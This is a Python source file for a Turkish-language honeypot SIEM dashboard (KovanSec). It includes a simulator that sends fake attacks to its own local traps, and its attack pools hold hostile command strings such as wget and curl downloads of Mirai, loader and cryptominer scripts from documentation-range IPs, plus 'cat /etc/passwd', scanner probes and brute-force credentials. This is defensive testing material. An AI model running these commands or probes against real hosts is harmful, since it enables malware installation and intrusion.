"""KovanSec SIEM REST API & Web Sunucusu (Port 8888).

Endpoint'ler:
  GET  /                       -> KovanSec SIEM Arayuzu (HTML/CSS/JS)
  GET  /api/stats              -> KPI, zaman cizelgesi, MITRE, kurallar, nobet durumu
  GET  /api/events             -> KQL-lite sorgu + filtre destekli olay akisi
  POST /api/events/triage      -> Olay triage durumu ve analist notu guncelleme
  GET  /api/blocklist          -> Kara listedeki IP'ler
  POST /api/blocklist/add      -> IP'yi kara listeye al (Active Response)
  POST /api/blocklist/remove   -> IP'nin engelini kaldir
  GET  /api/export/csv         -> Excel uyumlu CSV olay raporu indir
  GET  /api/export/json        -> Tam JSON SIEM veri paketi indir
  GET  /api/report             -> Yazdirilabilir Kurumsal SOC Olay Raporu (PDF/HTML)
  POST /api/simulate?scenario= -> Tekil veya tam test saldirisi gonder
  POST /api/shift/start        -> Belirlenen sure boyunca rastgele canli SOC nobet simulasyonu
  POST /api/shift/stop         -> Calisan SOC nobet simulasyonunu durdur
  POST /api/clear              -> Demo/test verilerini temizle
"""

from __future__ import annotations

import asyncio
import json
import random
import time
from pathlib import Path
from typing import Any
from urllib.parse import parse_qs, urlparse

from kovansec.models import TrapConfig
from kovansec.reporting import (
    generate_csv_report,
    generate_executive_html_report,
    generate_json_report,
)
from kovansec.storage import EventStorage
from kovansec.threat_intel import ThreatIntelService, save_api_keys_to_dotenv

WEB_INDEX_PATH = Path(__file__).parent / "web" / "index.html"

# Rastgele canli SOC nobet simulasyonu icin gercekci saldiri havuzlari
RANDOM_SSH_BANNERS = [
    b"SSH-2.0-Paramiko_2.11.0\r\n",
    b"SSH-2.0-libssh_0.8.1-scanner\r\n",
    b"SSH-2.0-Go-ssh-scanner\r\n",
    b"SSH-2.0-PuTTY_Release_0.74\r\n",
]
RANDOM_FTP_USERS = ["admin", "administrator", "root", "backup", "ftpuser", "finance"]
RANDOM_SENSITIVE_PATHS = [
    "/.env",
    "/.git/config",
    "/wp-login.php",
    "/phpmyadmin/index.php",
    "/backup.sql",
    "/config.php",
]
RANDOM_SCANNER_UAS = [
    "Nikto/2.5.0",
    "gobuster/3.6",
    "sqlmap/1.8.2",
    "zgrab/0.x",
    "Mozilla/5.0 (compatible; Nmap Scripting Engine)",
]
RANDOM_WEB_CREDS = [
    ("admin", "Admin123!"),
    ("root", "Kovan2026!"),
    ("devops", "Deploy@2026"),
    ("muhasebe", "Istanbul34!"),
    ("vpn_admin", "Welcome2026"),
    ("it_support", "P@ssw0rd1"),
]
RANDOM_TELNET_SESSIONS = [
    ("root", "toor123", ["whoami", "uname -a", "cat /etc/passwd", "exit"]),
    ("admin", "admin", ["id", "ls -la", "wget http://198.51.100.77/mirai_arm7.sh", "exit"]),
    ("root", "xc3511", ["pwd", "ls", "curl http://203.0.113.42/loader.sh", "exit"]),
    ("support", "support", ["whoami", "ls", "wget http://192.0.2.99/cryptominer.elf", "exit"]),
]


async def _send_raw_tcp(host: str, port: int, payload: bytes, read_first: bool = True) -> None:
    try:
        reader, writer = await asyncio.open_connection(host, port)
        if read_first:
            await asyncio.wait_for(reader.read(1024), timeout=1.5)
        if payload:
            writer.write(payload)
            await writer.drain()
        await asyncio.sleep(0.05)
        writer.close()
        await writer.wait_closed()
    except Exception:
        pass


async def _send_port_scan(host: str, port: int) -> None:
    try:
        _, writer = await asyncio.open_connection(host, port)
        writer.close()
        await writer.wait_closed()
    except Exception:
        pass


async def _send_telnet_session(
    host: str,
    port: int,
    user: str,
    pwd: str,
    commands: list[str],
) -> None:
    try:
        reader, writer = await asyncio.open_connection(host, port)
        await asyncio.wait_for(reader.read(1024), timeout=1.5)
        for line in (user, pwd, *commands):
            writer.write((line + "\r\n").encode())
            await writer.drain()
            await asyncio.wait_for(reader.read(1024), timeout=1.5)
        writer.close()
        await writer.wait_closed()
    except Exception:
        pass


async def fire_random_attack(traps: list[TrapConfig]) -> str:
    """Calisan tuzaklardan birine gercekci, rastgele tek bir saldiri yollar."""
    port_by_type = {
        t.name: ("127.0.0.1" if t.host == "0.0.0.0" else t.host, t.port)
        for t in traps
    }
    choices = ["port_scan", "ssh_bot", "ftp_brute", "web_env", "web_login", "telnet_mirai"]
    weights = [18, 16, 16, 18, 18, 14]
    picked = random.choices(choices, weights=weights, k=1)[0]

    if picked == "port_scan" and "ssh_trap" in port_by_type:
        h, p = port_by_type["ssh_trap"]
        await _send_port_scan(h, p)
    elif picked == "ssh_bot" and "ssh_trap" in port_by_type:
        h, p = port_by_type["ssh_trap"]
        await _send_raw_tcp(h, p, random.choice(RANDOM_SSH_BANNERS), read_first=True)
    elif picked == "ftp_brute" and "ftp_trap" in port_by_type:
        h, p = port_by_type["ftp_trap"]
        user = random.choice(RANDOM_FTP_USERS)
        await _send_raw_tcp(h, p, f"USER {user}\r\n".encode(), read_first=True)
    elif picked == "web_env" and "http_admin" in port_by_type:
        h, p = port_by_type["http_admin"]
        path = random.choice(RANDOM_SENSITIVE_PATHS)
        ua = random.choice(RANDOM_SCANNER_UAS)
        req = f"GET {path} HTTP/1.1\r\nHost: {h}:{p}\r\nUser-Agent: {ua}\r\n\r\n".encode()
        await _send_raw_tcp(h, p, req, read_first=False)
    elif picked == "web_login" and "http_admin" in port_by_type:
        h, p = port_by_type["http_admin"]
        user, pwd = random.choice(RANDOM_WEB_CREDS)
        ua = random.choice(["Hydra/9.5", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126.0"])
        body = f"username={user}&password={pwd}"
        req = (
            f"POST /login HTTP/1.1\r\n"
            f"Host: {h}:{p}\r\n"
            f"User-Agent: {ua}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: {len(body)}\r\n\r\n"
            f"{body}"
        ).encode()
        await _send_raw_tcp(h, p, req, read_first=False)
    elif picked == "telnet_mirai" and "telnet_shell" in port_by_type:
        h, p = port_by_type["telnet_shell"]
        user, pwd, cmds = random.choice(RANDOM_TELNET_SESSIONS)
        await _send_telnet_session(h, p, user, pwd, cmds)

    return picked


async def run_live_demo_wave(
    traps: list[TrapConfig],
    scenario: str = "all",
) -> int:
    """Calisan KovanSec tuzaklarina gercek TCP baglantilariyla test saldirisi yollar."""
    port_by_type = {
        t.name: ("127.0.0.1" if t.host == "0.0.0.0" else t.host, t.port)
        for t in traps
    }
    scenario = (scenario or "all").lower().strip()
    launched = 0
    tasks: list[Any] = []

    if scenario == "port_scan" and "ssh_trap" in port_by_type:
        h, p = port_by_type["ssh_trap"]
        tasks.append(_send_port_scan(h, p))
        launched += 1

    if scenario in ("all", "ssh_bot") and "ssh_trap" in port_by_type:
        h, p = port_by_type["ssh_trap"]
        tasks.append(_send_raw_tcp(h, p, b"SSH-2.0-Paramiko_2.11.0\r\n", read_first=True))
        launched += 1

    if scenario in ("all", "ftp_brute") and "ftp_trap" in port_by_type:
        h, p = port_by_type["ftp_trap"]
        tasks.append(_send_raw_tcp(h, p, b"USER administrator\r\n", read_first=True))
        launched += 1

    if scenario in ("all", "web_env") and "http_admin" in port_by_type:
        h, p = port_by_type["http_admin"]
        env_req = (
            b"GET /.env HTTP/1.1\r\n"
            b"Host: 127.0.0.1:8080\r\n"
            b"User-Agent: Nikto/2.5.0\r\n\r\n"
        )
        tasks.append(_send_raw_tcp(h, p, env_req, read_first=False))
        launched += 1

    if scenario in ("all", "web_login") and "http_admin" in port_by_type:
        h, p = port_by_type["http_admin"]
        body = "username=admin&password=SuperSecret2026!"
        login_req = (
            f"POST /login HTTP/1.1\r\n"
            f"Host: 127.0.0.1:8080\r\n"
            f"User-Agent: Hydra/9.5\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: {len(body)}\r\n\r\n"
            f"{body}"
        ).encode()
        tasks.append(_send_raw_tcp(h, p, login_req, read_first=False))
        launched += 1

    if scenario in ("all", "telnet_mirai") and "telnet_shell" in port_by_type:
        h, p = port_by_type["telnet_shell"]
        tasks.append(
            _send_telnet_session(
                h,
                p,
                "root",
                "KovanRoot2026!",
                ["whoami", "ls -la", "wget http://198.51.100.77/mirai_arm7.sh", "exit"],
            )
        )
        launched += 1

    if tasks:
        await asyncio.gather(*tasks)
        await asyncio.sleep(0.15)
    return launched


class DashboardServer:
    """Asenkron SIEM Web Arayuzu, JSON REST API ve Canli SOC Nobet Simulatoru."""

    def __init__(
        self,
        storage: EventStorage,
        traps: list[TrapConfig],
        intel: ThreatIntelService | None = None,
        host: str = "127.0.0.1",
        port: int = 8888,
    ) -> None:
        self.storage = storage
        self.traps = traps
        self.intel = intel or ThreatIntelService(storage)
        self.host = host
        self.port = port
        self.server: asyncio.Server | None = None

        # Canli SOC Nobet Simulasyonu durumu
        self._shift_task: asyncio.Task[None] | None = None
        self._shift_end_monotonic: float = 0.0
        self._shift_duration: int = 0
        self._shift_attacks_sent: int = 0
        self._shift_intensity: str = "normal"

    def get_shift_status(self) -> dict[str, Any]:
        active = self._shift_task is not None and not self._shift_task.done()
        remaining = max(0, int(round(self._shift_end_monotonic - time.monotonic()))) if active else 0
        return {
            "active": active,
            "remaining_seconds": remaining,
            "duration_seconds": self._shift_duration if active else 0,
            "attacks_sent": self._shift_attacks_sent,
            "intensity": self._shift_intensity,
        }

    async def _run_shift_loop(self, duration_seconds: int, intensity: str) -> None:
        # Yogunluga gore rastgele bekleme araligi (saniye)
        intervals = {
            "calm": (4.0, 8.0),
            "normal": (2.0, 5.0),
            "intense": (0.8, 2.2),
        }
        lo, hi = intervals.get(intensity, (2.0, 5.0))
        self._shift_duration = duration_seconds
        self._shift_attacks_sent = 0
        self._shift_intensity = intensity
        self._shift_end_monotonic = time.monotonic() + duration_seconds
        print(
            f"[SOC NOBETI] Canli rastgele saldiri simulasyonu basladi "
            f"({duration_seconds}s | yogunluk={intensity})"
        )
        try:
            while time.monotonic() < self._shift_end_monotonic:
                await fire_random_attack(self.traps)
                self._shift_attacks_sent += 1
                remaining = self._shift_end_monotonic - time.monotonic()
                if remaining <= 0:
                    break
                delay = min(remaining, random.uniform(lo, hi))
                await asyncio.sleep(delay)
        except asyncio.CancelledError:
            pass
        finally:
            print(
                f"[SOC NOBETI] Simulasyon tamamlandi "
                f"(toplam {self._shift_attacks_sent} rastgele saldiri gonderildi)."
            )

    async def start_shift(self, duration_seconds: int = 60, intensity: str = "normal") -> dict[str, Any]:
        await self.stop_shift()
        dur = max(10, min(600, int(duration_seconds)))
        clean_int = intensity if intensity in ("calm", "normal", "intense") else "normal"
        self._shift_task = asyncio.create_task(self._run_shift_loop(dur, clean_int))
        await asyncio.sleep(0.02)
        return self.get_shift_status()

    async def stop_shift(self) -> dict[str, Any]:
        if self._shift_task and not self._shift_task.done():
            self._shift_task.cancel()
            try:
                await self._shift_task
            except asyncio.CancelledError:
                pass
        self._shift_task = None
        return self.get_shift_status()

    def _http_response(
        self,
        status: str,
        content_type: str,
        body: bytes,
        extra_headers: str = "",
    ) -> bytes:
        header = (
            f"HTTP/1.1 {status}\r\n"
            f"Content-Type: {content_type}\r\n"
            f"Content-Length: {len(body)}\r\n"
            f"Cache-Control: no-store\r\n"
            f"X-Content-Type-Options: nosniff\r\n"
            f"{extra_headers}"
            f"Connection: close\r\n\r\n"
        ).encode("utf-8")
        return header + body

    def _json_response(self, data: Any, status: str = "200 OK") -> bytes:
        body = json.dumps(data, ensure_ascii=False).encode("utf-8")
        return self._http_response(status, "application/json; charset=utf-8", body)

    async def _read_http_request(
        self,
        reader: asyncio.StreamReader,
    ) -> tuple[str, str, dict[str, str], bytes] | None:
        raw = b""
        while b"\r\n\r\n" not in raw and len(raw) < 16384:
            chunk = await asyncio.wait_for(reader.read(4096), timeout=5.0)
            if not chunk:
                break
            raw += chunk
        if not raw:
            return None

        head_bytes, sep, body = raw.partition(b"\r\n\r\n")
        head_text = head_bytes.decode("utf-8", errors="replace")
        lines = head_text.split("\r\n")
        if not lines:
            return None
        parts = lines[0].split(" ")
        if len(parts) < 2:
            return None

        method, target = parts[0].upper(), parts[1]
        headers: dict[str, str] = {}
        for line in lines[1:]:
            if ":" in line:
                k, v = line.split(":", 1)
                headers[k.strip().lower()] = v.strip()

        content_length = int(headers.get("content-length", "0") or "0")
        content_length = min(content_length, 65536)
        while sep and len(body) < content_length:
            chunk = await asyncio.wait_for(
                reader.read(content_length - len(body)),
                timeout=3.0,
            )
            if not chunk:
                break
            body += chunk

        return method, target, headers, body

    def _parse_json_body(self, body: bytes) -> dict[str, Any]:
        if not body:
            return {}
        try:
            data = json.loads(body.decode("utf-8", errors="replace"))
            return data if isinstance(data, dict) else {}
        except json.JSONDecodeError:
            return {}

    async def _handle_request(
        self,
        reader: asyncio.StreamReader,
        writer: asyncio.StreamWriter,
    ) -> None:
        try:
            parsed_req = await self._read_http_request(reader)
            if parsed_req is None:
                return

            method, target, _, body = parsed_req
            parsed = urlparse(target)
            path = parsed.path
            query = parse_qs(parsed.query)

            if method == "GET" and path in ("/", "/index.html"):
                html = WEB_INDEX_PATH.read_bytes()
                resp = self._http_response("200 OK", "text/html; charset=utf-8", html)

            elif method == "GET" and path == "/api/stats":
                stats = self.storage.get_stats()
                stats["active_traps"] = [
                    {
                        "name": t.name,
                        "host": t.host,
                        "port": t.port,
                        "trap_type": t.trap_type,
                        "description": t.description,
                    }
                    for t in self.traps
                ]
                stats["shift"] = self.get_shift_status()
                resp = self._json_response(stats)

            elif method == "GET" and path == "/api/events":
                try:
                    limit = int(query.get("limit", ["100"])[0])
                except ValueError:
                    limit = 100
                events = self.storage.get_recent_events(
                    limit=limit,
                    severity=query.get("severity", [None])[0],
                    trap_name=query.get("trap", [None])[0],
                    status=query.get("status", [None])[0],
                    query=query.get("q", [None])[0],
                )
                resp = self._json_response({"events": events})

            elif method == "POST" and path == "/api/events/triage":
                payload = self._parse_json_body(body)
                event_id = int(payload.get("event_id", 0) or 0)
                status = str(payload.get("status", "open"))
                note = str(payload.get("analyst_note", ""))
                ok = self.storage.update_event_triage(event_id, status, note)
                resp = self._json_response({"updated": ok, "event_id": event_id, "status": status})

            elif method == "GET" and path == "/api/blocklist":
                resp = self._json_response({"blocklist": self.storage.get_blocklist()})

            elif method == "POST" and path == "/api/blocklist/add":
                payload = self._parse_json_body(body)
                ip = str(payload.get("ip", "")).strip()
                reason = str(payload.get("reason", "SOC Analisti tarafindan engellendi"))
                if not ip:
                    resp = self._json_response({"error": "IP gerekli"}, status="400 Bad Request")
                else:
                    self.storage.block_ip(ip, reason)
                    resp = self._json_response({"status": "blocked", "ip": ip})

            elif method == "POST" and path == "/api/blocklist/remove":
                payload = self._parse_json_body(body)
                ip = str(payload.get("ip", "")).strip()
                removed = self.storage.unblock_ip(ip)
                resp = self._json_response({"removed": removed, "ip": ip})

            elif method == "POST" and path == "/api/shift/start":
                payload = self._parse_json_body(body)
                duration = int(payload.get("duration_seconds", 60) or 60)
                intensity = str(payload.get("intensity", "normal"))
                st = await self.start_shift(duration_seconds=duration, intensity=intensity)
                resp = self._json_response({"status": "started", "shift": st})

            elif method == "POST" and path == "/api/shift/stop":
                st = await self.stop_shift()
                resp = self._json_response({"status": "stopped", "shift": st})

            elif method == "GET" and path == "/api/intel/status":
                resp = self._json_response(
                    {
                        "providers": self.intel.get_provider_status(),
                        "cache": self.storage.list_cached_intel(limit=40),
                    }
                )

            elif method == "POST" and path == "/api/intel/lookup":
                payload = self._parse_json_body(body)
                indicator = str(payload.get("indicator", "")).strip()
                force = bool(payload.get("force_refresh", False))
                if not indicator:
                    resp = self._json_response({"error": "IP veya URL gerekli"}, status="400 Bad Request")
                else:
                    result = await self.intel.lookup(indicator, force_refresh=force)
                    resp = self._json_response(result)

            elif method == "POST" and path == "/api/intel/config":
                payload = self._parse_json_body(body)
                abuse_key = payload.get("abuseipdb_key")
                vt_key = payload.get("virustotal_key")
                save_api_keys_to_dotenv(
                    abuseipdb_key=str(abuse_key) if abuse_key is not None else None,
                    virustotal_key=str(vt_key) if vt_key is not None else None,
                )
                resp = self._json_response(
                    {
                        "status": "saved",
                        "providers": self.intel.get_provider_status(),
                    }
                )

            elif method == "GET" and path == "/api/export/csv":
                csv_bytes = generate_csv_report(self.storage)
                resp = self._http_response(
                    "200 OK",
                    "text/csv; charset=utf-8",
                    csv_bytes,
                    extra_headers='Content-Disposition: attachment; filename="kovansec_siem_report.csv"\r\n',
                )

            elif method == "GET" and path == "/api/export/json":
                json_bytes = generate_json_report(self.storage)
                resp = self._http_response(
                    "200 OK",
                    "application/json; charset=utf-8",
                    json_bytes,
                    extra_headers='Content-Disposition: attachment; filename="kovansec_siem_report.json"\r\n',
                )

            elif method == "GET" and path == "/api/report":
                report_html = generate_executive_html_report(self.storage)
                resp = self._http_response("200 OK", "text/html; charset=utf-8", report_html)

            elif method == "POST" and path == "/api/simulate":
                scenario = query.get("scenario", ["all"])[0]
                count = await run_live_demo_wave(self.traps, scenario=scenario)
                resp = self._json_response(
                    {"status": "ok", "scenario": scenario, "attacks_launched": count}
                )

            elif method == "POST" and path == "/api/clear":
                self.storage.clear_events()
                resp = self._json_response({"status": "cleared"})

            else:
                resp = self._json_response({"error": "Not Found"}, status="404 Not Found")

            writer.write(resp)
            await writer.drain()
        except (asyncio.TimeoutError, ConnectionResetError, BrokenPipeError, OSError):
            pass
        finally:
            writer.close()
            try:
                await writer.wait_closed()
            except OSError:
                pass

    async def start(self) -> None:
        self.server = await asyncio.start_server(
            self._handle_request,
            host=self.host,
            port=self.port,
            reuse_address=True,
        )
        print(f"  [*] SOC SIEM Konsolu aktif -> http://{self.host}:{self.port}")

    async def stop(self) -> None:
        await self.stop_shift()
        if self.server:
            self.server.close()
            await self.server.wait_closed()
            self.server = None
